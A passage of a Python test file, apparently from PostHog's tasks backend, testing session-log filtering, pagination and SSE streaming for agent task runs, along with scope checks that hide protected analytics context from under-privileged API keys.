        object_storage.write(run.log_url, content.encode("utf-8"))

    def _events_url(self, task, run):
        return f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/session_logs/"

    def test_session_logs_returns_all_entries_unfiltered(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        entries = [
            self._make_session_update_entry("user_message", "2026-01-01T00:00:01Z"),
            self._make_session_update_entry("agent_message", "2026-01-01T00:00:02Z"),
            self._make_session_update_entry("tool_call", "2026-01-01T00:00:03Z"),
        ]
        self._seed_log(task, run, entries)

        response = self.client.get(self._events_url(task, run))
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(data, entries)
        self.assertEqual(response["X-Total-Count"], "3")
        self.assertEqual(response["X-Filtered-Count"], "3")

    @parameterized.expand([("logs",), ("session_logs",), ("task_session",), ("stream_token",), ("",)])
    def test_query_context_requires_analytics_scopes_on_every_trace_route(self, route: str) -> None:
        task = self.create_task()
        query = TASK_ANALYTICS_QUERY
        original = TaskRun.objects.create(
            task=task,
            team=self.team,
            state={"analytics_query_context": [query], "task_summary": "Protected metric findings"},
        )
        run = task.create_run(extra_state={"resume_from_run_id": str(original.id)})
        assert run.state["analytics_query_context"] == [query]
        Task.objects.filter(pk=task.pk).update(
            status=Task.Status.IDLE, status_reason=Task.StatusReason.UNEXPECTED_FAILURE, status_detail="Protected error"
        )
        raw_key = generate_random_token_personal()
        key = PersonalAPIKey.objects.create(
            label="Trace reader", user=self.user, secure_value=hash_key_value(raw_key), scopes=["task:read"]
        )
        self.client.logout()
        self.client.credentials(HTTP_AUTHORIZATION=f"Bearer {raw_key}")
        url = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/{route + '/' if route else ''}"
        response = self.client.get(url)
        assert response.status_code == status.HTTP_403_FORBIDDEN
        if route == "session_logs":
            summaries_url = "/api/projects/@current/tasks/summaries/"
            denied = self.client.post(summaries_url, {"ids": [str(task.id)]}, format="json")
            assert denied.status_code == status.HTTP_200_OK
            assert denied.json()["results"][0]["latest_run"]["task_summary"] is None
            TaskRun.objects.filter(pk=run.pk).update(status=TaskRun.Status.FAILED, error_message="Protected error")
            redacted = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
            assert redacted.json()["latest_run"]["task_summary"] is None
            assert redacted.json()["status_detail"] is None
            key.scopes = ["task:read", "query:read", "event_definition:read"]
            key.save(update_fields=["scopes"])
            self._seed_log(task, original, [self._make_posthog_entry("_posthog/user_message", "2026-01-01T00:00:00Z")])
            allowed = self.client.get(url)
            assert allowed.status_code == status.HTTP_200_OK
            assert len(allowed.json()) == 1
            readable = self.client.post(summaries_url, {"ids": [str(task.id)]}, format="json")
            assert readable.json()["results"][0]["latest_run"]["task_summary"] == "Protected metric findings"
            readable_run = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/")
            assert readable_run.json()["task_summary"] == "Protected metric findings"
            assert (
                self.client.get(f"/api/projects/@current/tasks/{task.id}/").json()["status_detail"] == "Protected error"
            )
        detail = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        assert detail.status_code == status.HTTP_200_OK
        assert detail.json()["latest_run"]["log_url"] is None
        assert "analytics_query_context" not in detail.json()["latest_run"]["state"]
        if route == "session_logs":
            assert detail.json()["latest_run"]["task_summary"] == "Protected metric findings"

    @parameterized.expand(
        [
            ("pi_session_log_entries", True, "log_entries/?start=0"),
            ("pi_session_logs", True, "logs/"),
            ("pi_session_stream", True, "stream/"),
            ("pi_session_stream_token", True, "stream_token/"),
            ("resume_chain_log_entries", False, "log_entries/"),
            ("resume_chain_session_logs", False, "session_logs/"),
        ]
    )
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    def test_log_reads_check_the_analytics_context_of_every_run_in_the_chain(
        self, _name: str, pi_session: bool, route: str
    ) -> None:
        protected = {"analytics_query_context": [TASK_ANALYTICS_QUERY]}
        if pi_session:
            task = self.create_task(runtime=Task.Runtime.PI)
            session = TaskSession.create_for_task(task)
            TaskRun.objects.create(
                task=task,
                team=self.team,
                active_task_session=session,
                state=protected,
                created_at=django_timezone.now() - timedelta(hours=1),
            )
            run = TaskRun.objects.create(task=task, team=self.team, active_task_session=session)
        else:
            task = self.create_task()
            ancestor = TaskRun.objects.create(task=task, team=self.team, state=protected)
            run = TaskRun.objects.create(task=task, team=self.team, state={"resume_from_run_id": str(ancestor.id)})
        raw_key = generate_random_token_personal()
        key = PersonalAPIKey.objects.create(
            label="Log reader", user=self.user, secure_value=hash_key_value(raw_key), scopes=["task:read"]
        )
        self.client.logout()
        self.client.credentials(HTTP_AUTHORIZATION=f"Bearer {raw_key}")
        url = f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/{route}"

        denied = self.client.get(url)
        key.scopes = ["task:read", "query:read", "event_definition:read"]
        key.save(update_fields=["scopes"])
        allowed = self.client.get(url)

        self.assertEqual((denied.status_code, allowed.status_code), (status.HTTP_403_FORBIDDEN, status.HTTP_200_OK))

    def test_failure_detail_of_a_protected_run_stays_hidden_once_a_newer_run_exists(self) -> None:
        task = self.create_task()
        TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.FAILED,
            error_message="Protected error",
            state={"analytics_query_context": [TASK_ANALYTICS_QUERY]},
            created_at=django_timezone.now() - timedelta(hours=1),
        )
        Task.objects.filter(pk=task.pk).update(
            status=Task.Status.IDLE, status_reason=Task.StatusReason.UNEXPECTED_FAILURE, status_detail="Protected error"
        )
        TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.QUEUED)
        raw_key = generate_random_token_personal()
        PersonalAPIKey.objects.create(
            label="Task reader", user=self.user, secure_value=hash_key_value(raw_key), scopes=["task:read"]
        )
        self.client.logout()
        self.client.credentials(HTTP_AUTHORIZATION=f"Bearer {raw_key}")

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")

        assert response.status_code == status.HTTP_200_OK
        assert response.json()["status_detail"] is None

    def test_ordinary_resumed_task_details_do_not_scan_ancestors(self):
        task = self.create_task()
        original = TaskRun.objects.create(task=task, team=self.team)
        task.create_run(extra_state={"resume_from_run_id": str(original.id)})
        with patch(
            "products.tasks.backend.models.TaskRun.get_resume_chain", side_effect=AssertionError("Ancestor scan")
        ):
            response = self.client.get(f"/api/projects/@current/tasks/{task.id}/")
        assert response.status_code == status.HTTP_200_OK

    def test_session_logs_empty_log(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        # No log written to S3

        response = self.client.get(self._events_url(task, run))
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data), 0)
        self.assertEqual(response["X-Total-Count"], "0")
        self.assertEqual(response["X-Filtered-Count"], "0")

    def test_session_logs_walks_resume_chain(self):
        task = self.create_task()
        ancestor = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)
        resumed = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={"resume_from_run_id": str(ancestor.id)},
        )

        self._seed_log(
            task,
            ancestor,
            [
                self._make_session_update_entry("user_message", "2026-01-01T00:00:01Z"),
                self._make_session_update_entry("agent_message", "2026-01-01T00:00:02Z"),
            ],
        )
        self._seed_log(
            task,
            resumed,
            [self._make_session_update_entry("agent_message", "2026-01-01T00:00:03Z")],
        )

        response = self.client.get(self._events_url(task, resumed))
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(
            [e["notification"]["params"]["update"]["sessionUpdate"] for e in data],
            ["user_message", "agent_message", "agent_message"],
        )
        self.assertEqual(
            [e["timestamp"] for e in data],
            ["2026-01-01T00:00:01Z", "2026-01-01T00:00:02Z", "2026-01-01T00:00:03Z"],
        )
        self.assertEqual(response["X-Total-Count"], "3")

    def test_session_logs_filter_by_event_types(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        entries = [
            self._make_session_update_entry("user_message", "2026-01-01T00:00:01Z"),
            self._make_session_update_entry("agent_message", "2026-01-01T00:00:02Z"),
            self._make_session_update_entry("tool_call", "2026-01-01T00:00:03Z"),
            self._make_session_update_entry("tool_result", "2026-01-01T00:00:04Z"),
            self._make_session_update_entry("agent_message", "2026-01-01T00:00:05Z"),
        ]
        self._seed_log(task, run, entries)

        response = self.client.get(self._events_url(task, run) + "?event_types=tool_call,tool_result")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data), 2)
        self.assertEqual(response["X-Total-Count"], "5")
        self.assertEqual(response["X-Filtered-Count"], "2")
        types = [e["notification"]["params"]["update"]["sessionUpdate"] for e in data]
        self.assertEqual(types, ["tool_call", "tool_result"])

    def test_session_logs_filter_by_exclude_types(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        entries = [
            self._make_session_update_entry("user_message", "2026-01-01T00:00:01Z"),
            self._make_session_update_entry("agent_message", "2026-01-01T00:00:02Z"),
            self._make_session_update_entry("tool_call", "2026-01-01T00:00:03Z"),
        ]
        self._seed_log(task, run, entries)

        response = self.client.get(self._events_url(task, run) + "?exclude_types=agent_message")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data), 2)
        self.assertEqual(response["X-Filtered-Count"], "2")
        types = [e["notification"]["params"]["update"]["sessionUpdate"] for e in data]
        self.assertEqual(types, ["user_message", "tool_call"])

    def test_session_logs_filter_by_after_timestamp(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        entries = [
            self._make_session_update_entry("user_message", "2026-01-01T10:00:00Z"),
            self._make_session_update_entry("agent_message", "2026-01-01T10:05:00Z"),
            self._make_session_update_entry("tool_call", "2026-01-01T10:10:00Z"),
            self._make_session_update_entry("tool_result", "2026-01-01T10:15:00Z"),
        ]
        self._seed_log(task, run, entries)

        # After the second entry — should return only the last two
        response = self.client.get(self._events_url(task, run) + "?after=2026-01-01T10:05:00Z")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data), 2)
        self.assertEqual(response["X-Total-Count"], "4")
        self.assertEqual(response["X-Filtered-Count"], "2")
        types = [e["notification"]["params"]["update"]["sessionUpdate"] for e in data]
        self.assertEqual(types, ["tool_call", "tool_result"])

    def test_session_logs_filter_after_handles_z_and_offset_formats(self):
        """Timestamps with Z suffix and +00:00 suffix should compare correctly."""
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        entries = [
            self._make_session_update_entry("user_message", "2026-01-01T10:00:00Z"),
            self._make_session_update_entry("agent_message", "2026-01-01T10:00:00.500Z"),
            self._make_session_update_entry("tool_call", "2026-01-01T10:00:01Z"),
        ]
        self._seed_log(task, run, entries)

        # Use +00:00 format for the after param — should still match Z-format timestamps
        response = self.client.get(self._events_url(task, run) + "?after=2026-01-01T10:00:00%2B00:00")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data), 2)
        types = [e["notification"]["params"]["update"]["sessionUpdate"] for e in data]
        self.assertEqual(types, ["agent_message", "tool_call"])

    def test_session_logs_limit(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        entries = [self._make_session_update_entry("user_message", f"2026-01-01T00:00:{i:02d}Z") for i in range(10)]
        self._seed_log(task, run, entries)

        response = self.client.get(self._events_url(task, run) + "?limit=3")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data), 3)
        self.assertEqual(response["X-Total-Count"], "10")
        self.assertEqual(response["X-Filtered-Count"], "10")
        self.assertEqual(response["X-Matching-Count"], "10")
        self.assertEqual(response["X-Has-More"], "true")

    def test_session_logs_caps_page_size_by_bytes(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        entries = [
            self._make_session_update_entry("agent_message", "2026-01-01T00:00:00Z", text="x" * 400),
            self._make_session_update_entry("agent_message", "2026-01-01T00:00:01Z", text="x" * 400),
            self._make_session_update_entry("agent_message", "2026-01-01T00:00:02Z", text="x" * 5000),
            self._make_session_update_entry("agent_message", "2026-01-01T00:00:03Z", text="x" * 400),
        ]
        self._seed_log(task, run, entries)

        with patch("products.tasks.backend.presentation.views.api.SESSION_LOG_PAGE_MAX_BYTES", 600):
            collected: list = []
            offset = 0
            pages = 0
            oversized_returned_alone = False
            while True:
                response = self.client.get(self._events_url(task, run) + f"?limit=100&offset={offset}")
                self.assertEqual(response.status_code, status.HTTP_200_OK)
                page = response.json()
                self.assertGreaterEqual(len(page), 1)
                if any(len(json.dumps(e)) > 600 for e in page):
                    self.assertEqual(len(page), 1)
                    oversized_returned_alone = True
                collected.extend(page)
                offset += len(page)
                pages += 1
                if response["X-Has-More"] != "true":
                    break

        self.assertGreater(pages, 1)
        self.assertTrue(oversized_returned_alone)
        self.assertEqual(response["X-Total-Count"], "4")
        self.assertEqual(
            [e["timestamp"] for e in collected],
            [f"2026-01-01T00:00:0{i}Z" for i in range(4)],
        )

    def test_session_logs_offset(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        entries = [self._make_session_update_entry("user_message", f"2026-01-01T00:00:{i:02d}Z") for i in range(6)]
        self._seed_log(task, run, entries)

        response = self.client.get(self._events_url(task, run) + "?limit=2&offset=2")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data), 2)
        self.assertEqual(data[0]["timestamp"], "2026-01-01T00:00:02Z")
        self.assertEqual(data[1]["timestamp"], "2026-01-01T00:00:03Z")
        self.assertEqual(response["X-Total-Count"], "6")
        self.assertEqual(response["X-Filtered-Count"], "6")
        self.assertEqual(response["X-Matching-Count"], "6")
        self.assertEqual(response["X-Has-More"], "true")

    def test_session_logs_combined_filters(self):
        """Test after + event_types + limit together."""
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        entries = [
            self._make_session_update_entry("user_message", "2026-01-01T10:00:00Z"),
            self._make_session_update_entry("tool_call", "2026-01-01T10:01:00Z"),
            self._make_session_update_entry("agent_message", "2026-01-01T10:02:00Z"),
            self._make_session_update_entry("tool_call", "2026-01-01T10:03:00Z"),
            self._make_session_update_entry("agent_message", "2026-01-01T10:04:00Z"),
            self._make_session_update_entry("tool_call", "2026-01-01T10:05:00Z"),
        ]
        self._seed_log(task, run, entries)

        # After 10:01, only tool_call, limit 1
        response = self.client.get(
            self._events_url(task, run) + "?after=2026-01-01T10:01:00Z&event_types=tool_call&limit=1"
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data), 1)
        self.assertEqual(data[0]["timestamp"], "2026-01-01T10:03:00Z")

    def test_session_logs_posthog_method_filtering(self):
        """_posthog/* events should be filterable by their method name."""
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        entries = [
            self._make_session_update_entry("user_message", "2026-01-01T00:00:01Z"),
            self._make_posthog_entry("_posthog/sdk_session", "2026-01-01T00:00:02Z", sessionId="s1"),
            self._make_posthog_entry("_posthog/session/resume", "2026-01-01T00:00:03Z", sessionId="s1"),
            self._make_session_update_entry("agent_message", "2026-01-01T00:00:04Z"),
        ]
        self._seed_log(task, run, entries)

        response = self.client.get(
            self._events_url(task, run) + "?event_types=_posthog/sdk_session,_posthog/session/resume"
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertEqual(len(data), 2)
        methods = [e["notification"]["method"] for e in data]
        self.assertEqual(methods, ["_posthog/sdk_session", "_posthog/session/resume"])

    def test_session_logs_server_timing_header(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        entries = [self._make_session_update_entry("user_message", "2026-01-01T00:00:01Z")]
        self._seed_log(task, run, entries)

        response = self.client.get(self._events_url(task, run))
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertIn("Server-Timing", response)
        self.assertIn("s3_read", response["Server-Timing"])
        self.assertIn("filter", response["Server-Timing"])


class TestTaskRunStreamAPI(BaseTaskAPITest):
    def _stream_url(self, task: Task, run: TaskRun, suffix: str = "") -> str:
        return f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/stream/{suffix}"

    def _mark_stream_complete(self, run: TaskRun) -> None:
        async def _mark() -> None:
            redis_stream = TaskRunRedisStream(get_task_run_stream_key(str(run.id)))
            await redis_stream.mark_complete()

        asyncio.run(_mark())

    def _read_stream_ids(self, run: TaskRun) -> list[str]:
        async def _read() -> list[str]:
            redis_stream = TaskRunRedisStream(get_task_run_stream_key(str(run.id)))
            messages = await redis_stream._redis_client.xrange(get_task_run_stream_key(str(run.id)))
            return [msg_id.decode("utf-8") if isinstance(msg_id, bytes) else msg_id for msg_id, _ in messages]

        return asyncio.run(_read())

    def _collect_sse_events(self, response) -> list[dict]:
        content = b"".join(response.streaming_content).decode("utf-8")
        events: list[dict] = []
        for block in [part.strip() for part in content.split("\n\n") if part.strip()]:
            event_name = None
            event_id = None
            data = None
            for line in block.splitlines():
                if line.startswith("event: "):
                    event_name = line[7:]
                elif line.startswith("id: "):
                    event_id = line[4:]
                elif line.startswith("data: "):
                    data = json.loads(line[6:])
            events.append({"event": event_name, "id": event_id, "data": data})
        return events

    def test_stream_replays_events_with_ids(self):
        task = self.create_task()
        run = task.create_run()
        run.emit_console_event("info", "hello")
        self._mark_stream_complete(run)

        response = self.client.get(self._stream_url(task, run), headers={"accept": "text/event-stream"})

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        events = self._collect_sse_events(response)
        self.assertGreaterEqual(len(events), 2)
        self.assertEqual(events[0]["data"]["type"], "task_run_state")
        self.assertIsNotNone(events[0]["id"])
        self.assertEqual(events[1]["data"]["notification"]["method"], "_posthog/console")

    def test_stream_hides_a_workflow_summary(self):
        owner = self.create_organization_user("workflow-owner")
        task = self.create_task("Workflow task", created_by=owner)
        task.origin_product = Task.OriginProduct.WORKFLOW
        task.save(update_fields=["origin_product"])
        run = TaskRun.objects.create(
            team=self.team,
            task=task,
            status=TaskRun.Status.IN_PROGRESS,
            state={"task_summary": "Private workflow context"},
        )
        run.publish_stream_state_event()
        self._mark_stream_complete(run)

        response = self.client.get(self._stream_url(task, run), headers={"accept": "text/event-stream"})

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        events = self._collect_sse_events(response)
        state_events = [event["data"] for event in events if event["data"].get("type") == "task_run_state"]
        self.assertTrue(state_events)
        self.assertTrue(all(event["task_summary"] is None for event in state_events))

    def test_stream_resumes_from_last_event_id(self):
        task = self.create_task()
        run = task.create_run()
        run.emit_console_event("info", "first")
        run.emit_sandbox_output("stdout", "stderr", 0)
        stream_ids = self._read_stream_ids(run)
        self._mark_stream_complete(run)

        response = self.client.get(self._stream_url(task, run), headers={"last-event-id": stream_ids[1]})

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        events = self._collect_sse_events(response)
        data_events = [event for event in events if event["event"] != "stream-end"]
        self.assertEqual(len(data_events), 1)
        self.assertEqual(data_events[0]["data"]["notification"]["method"], "_posthog/sandbox_output")
        self.assertEqual(events[-1]["event"], "stream-end")

    def test_stream_start_latest_only_yields_new_events(self):
        task = self.create_task()
        run = task.create_run()  # publishes a task_run_state event the latest cursor must skip

        new_event = {
            "type": "notification",
            "timestamp": "2026-01-01T00:00:01Z",
            "notification": {
                "jsonrpc": "2.0",
                "method": "_posthog/console",
                "params": {"sessionId": str(run.id), "level": "info", "message": "late hello"},
            },
        }

        # Append the new event the instant the handler captures the latest cursor, on the
        # handler's own event loop. A background thread would mutate the shared in-memory
        # fakeredis concurrently with the reader, which is racy and flakes in CI.
        real_get_latest = TaskRunRedisStream.get_latest_stream_id

        async def get_latest_then_publish(redis_stream: TaskRunRedisStream) -> str | None:
            latest_id = await real_get_latest(redis_stream)
            await redis_stream.write_event(new_event)
            await redis_stream.mark_complete()
            return latest_id

        with patch.object(TaskRunRedisStream, "get_latest_stream_id", get_latest_then_publish):
            response = self.client.get(self._stream_url(task, run) + "?start=latest")
            events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data_events = [event for event in events if event["event"] not in ("stream-end", "keepalive")]
        self.assertGreaterEqual(len(data_events), 1)
        self.assertTrue(
            all(event["data"]["notification"]["method"] == "_posthog/console" for event in data_events), data_events
        )
        self.assertEqual(data_events[-1]["data"]["notification"]["params"]["message"], "late hello")
        self.assertEqual(events[-1]["event"], "stream-end")

    def _make_thin_tail_run_with_backlog(
        self, tail_event_ids: list[str] | None = None, tail_method: str = "_posthog/live"
    ) -> tuple[Task, TaskRun]:
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={"stream_thin_tail": True},
        )
        backlog = [
            {
                "type": "notification",
                "timestamp": "2026-01-01T00:00:01Z",
                "event_id": "boot1-2",
                "first_event_id": "boot1-1",
                "notification": {"jsonrpc": "2.0", "method": "session/update", "params": {}},
            },
            {
                "type": "notification",
                "timestamp": "2026-01-01T00:00:02Z",
                "event_id": "boot1-3",
                "notification": {"jsonrpc": "2.0", "method": "_posthog/console", "params": {}},
            },
        ]
        object_storage.write(run.log_url, "\n".join(json.dumps(entry) for entry in backlog).encode("utf-8"))

        if tail_event_ids is None:
            tail = [
                {"type": "notification", "event_id": "boot1-1", "notification": {"method": "chunk"}},
                {"type": "notification", "event_id": "boot1-3", "notification": {"method": "_posthog/console"}},
                {"type": "notification", "event_id": "boot1-4", "notification": {"method": "_posthog/live"}},
                {"type": "notification", "notification": {"method": "_posthog/unstamped"}},
            ]
        else:
            notification: dict = (
                {"method": "session/update", "params": {"update": {"sessionUpdate": tail_method}}}
                if tail_method.startswith("agent_")
                else {"method": tail_method}
            )
            tail = [
                {"type": "notification", "event_id": event_id, "notification": notification}
                for event_id in tail_event_ids
            ]

        async def _write() -> None:
            redis_stream = TaskRunRedisStream(get_task_run_stream_key(str(run.id)))
            for event in tail:
                await redis_stream.write_event(event)
            await redis_stream.mark_complete()

        asyncio.run(_write())
        return task, run

    def test_stream_thin_tail_serves_backlog_then_deduped_tail(self):
        task, run = self._make_thin_tail_run_with_backlog()

        response = self.client.get(self._stream_url(task, run), headers={"accept": "text/event-stream"})
        events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data_events = [event for event in events if event["event"] is None]
        self.assertEqual([event["id"] for event in data_events[:2]], ["log-0", "log-1"])
        self.assertEqual(
            [event["data"].get("event_id") for event in data_events[2:]],
            ["boot1-4", None],
        )
        self.assertEqual(events[-1]["event"], "stream-end")
        self.assertEqual(views_api._backlog_inflight_bytes, 0)

    def test_stream_thin_tail_resumes_backlog_from_log_cursor(self):
        task, run = self._make_thin_tail_run_with_backlog()

        response = self.client.get(self._stream_url(task, run), headers={"last-event-id": "log-0"})
        events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data_events = [event for event in events if event["event"] is None]
        self.assertEqual(data_events[0]["id"], "log-1")
        self.assertNotIn("log-0", [event["id"] for event in data_events])
        self.assertEqual(
            [event["data"].get("event_id") for event in data_events[1:]],
            ["boot1-4", None],
        )

    @override_settings(TASK_RUN_STREAM_THIN_TAIL_ORIGINS=["user_created"])
    def test_stream_thin_tail_pinned_at_run_creation_except_pi(self):
        run = self.create_task().create_run()
        self.assertIs(run.state["stream_thin_tail"], True)

        # Pi tasks are forced onto the agent-proxy read leg, which has no backlog.
        pi_run = self.create_task(runtime=Task.Runtime.PI).create_run()
        self.assertIs(pi_run.state["stream_thin_tail"], False)

    def test_stream_thin_tail_trimmed_redis_cursor_falls_back_to_backlog(self):
        task, run = self._make_thin_tail_run_with_backlog()

        # A Redis id older than the oldest surviving entry: the resume point was trimmed.
        response = self.client.get(self._stream_url(task, run), headers={"last-event-id": "0-1"})
        events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data_events = [event for event in events if event["event"] is None]
        self.assertEqual([event["id"] for event in data_events[:2]], ["log-0", "log-1"])
        self.assertEqual(
            [event["data"].get("event_id") for event in data_events[2:]],
            ["boot1-4", None],
        )
        self.assertEqual(events[-1]["event"], "stream-end")

    @parameterized.expand(
        [
            ("overlap", ["boot1-3", "boot1-6"], "_posthog/live", False),
            ("in_flight_chunks", ["boot1-6", "boot1-7"], "agent_message_chunk", False),
            ("trimmed_unlogged", ["boot1-6", "boot1-7"], "_posthog/live", True),
        ]
    )
    def test_stream_thin_tail_backlog_gap_counted_only_when_log_lags_trim(
        self, _name: str, tail_event_ids: list[str], method: str, expect_gap: bool
    ):
        task, run = self._make_thin_tail_run_with_backlog(tail_event_ids=tail_event_ids, tail_method=method)

        with patch.object(views_api, "observe_stream_backlog_gap") as observe_gap:
            response = self.client.get(self._stream_url(task, run), headers={"accept": "text/event-stream"})
            events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(events[-1]["event"], "stream-end")
        self.assertEqual(observe_gap.call_count, 1 if expect_gap else 0)

    def test_stream_thin_tail_out_of_range_log_cursor_replays_in_full(self):
        task, run = self._make_thin_tail_run_with_backlog()

        response = self.client.get(self._stream_url(task, run), headers={"last-event-id": "log-99"})
        events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data_events = [event for event in events if event["event"] is None]
        self.assertEqual([event["id"] for event in data_events[:2]], ["log-0", "log-1"])
        self.assertEqual(events[-1]["event"], "stream-end")

    def test_stream_thin_tail_rotates_during_backlog_replay(self):
        task, run = self._make_thin_tail_run_with_backlog()

        # A cap of 0 trips the elapsed check on the first backlog frame; without the
        # in-loop check a slow replay would hold its stream slot past the cap.
        with patch("products.tasks.backend.presentation.views.api.TASK_RUN_STREAM_CONNECTION_MAX_SECONDS", 0):
            response = self.client.get(self._stream_url(task, run), headers={"accept": "text/event-stream"})
            events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data_events = [event for event in events if event["event"] is None]
        self.assertEqual([event["id"] for event in data_events], ["log-0"])
        self.assertEqual(events[-1], {"event": "end", "id": None, "data": {"type": "rotated"}})
        self.assertEqual(views_api._backlog_inflight_bytes, 0)

    def test_stream_thin_tail_backlog_read_failure_emits_retryable_error(self):
        task, run = self._make_thin_tail_run_with_backlog()

        with patch(
            "products.tasks.backend.facade.api.read_task_run_log_content",
            side_effect=Exception("storage timeout"),
        ):
            response = self.client.get(self._stream_url(task, run), headers={"accept": "text/event-stream"})
            events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual([event["event"] for event in events], ["error"])
        self.assertEqual(events[0]["data"], {"error": "Backlog unavailable"})
        self.assertEqual(views_api._backlog_inflight_bytes, 0)

    def test_stream_thin_tail_expired_redis_cursor_replays_backlog_before_drained_end(self):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            state={"stream_thin_tail": True},
        )
        backlog = [
            {"type": "notification", "event_id": "boot1-1", "notification": {"method": "chunk"}},
            {"type": "notification", "event_id": "boot1-2", "notification": {"method": "chunk"}},
        ]
        object_storage.write(run.log_url, "\n".join(json.dumps(entry) for entry in backlog).encode("utf-8"))

        response = self.client.get(self._stream_url(task, run), headers={"last-event-id": "0-1"})
        events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual([event["event"] for event in events], [None, None, None, "stream-end"])
        self.assertEqual([event["id"] for event in events[:2]], ["log-0", "log-1"])
        self.assertEqual(events[2]["data"]["type"], "task_run_state")
        self.assertEqual(events[-1]["data"], {"status": "complete"})

    @override_settings(TASK_RUN_STREAM_BACKLOG_INFLIGHT_MAX_BYTES=0)
    def test_stream_thin_tail_backlog_over_replay_budget_emits_retryable_error(self):
        task, run = self._make_thin_tail_run_with_backlog()

        response = self.client.get(self._stream_url(task, run), headers={"accept": "text/event-stream"})
        events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual([event["event"] for event in events], ["error"])
        self.assertEqual(events[0]["data"], {"error": "Backlog busy"})
        self.assertEqual(views_api._backlog_inflight_bytes, 0)

    @override_settings(TASK_RUN_STREAM_BACKLOG_MAX_BYTES=1)
    def test_stream_thin_tail_oversized_backlog_degrades_to_live_window(self):
        task, run = self._make_thin_tail_run_with_backlog()

        response = self.client.get(self._stream_url(task, run), headers={"accept": "text/event-stream"})
        events = self._collect_sse_events(response)

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        data_events = [event for event in events if event["event"] is None]
        self.assertNotIn("log-0", [event["id"] for event in data_events])
        self.assertEqual(
            [event["data"].get("event_id") for event in data_events],
            ["boot1-1", "boot1-3", "boot1-4", None],
        )
        self.assertEqual(events[-1]["event"], "stream-end")

    def test_stream_terminal_run_with_missing_stream_ends_immediately(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)

        with (
            patch.object(TaskRunRedisStream, "exists", new=AsyncMock(return_value=False)),
            patch("products.tasks.backend.presentation.views.api.TASK_RUN_STREAM_WAIT_TIMEOUT_SECONDS", 0.2),
        ):
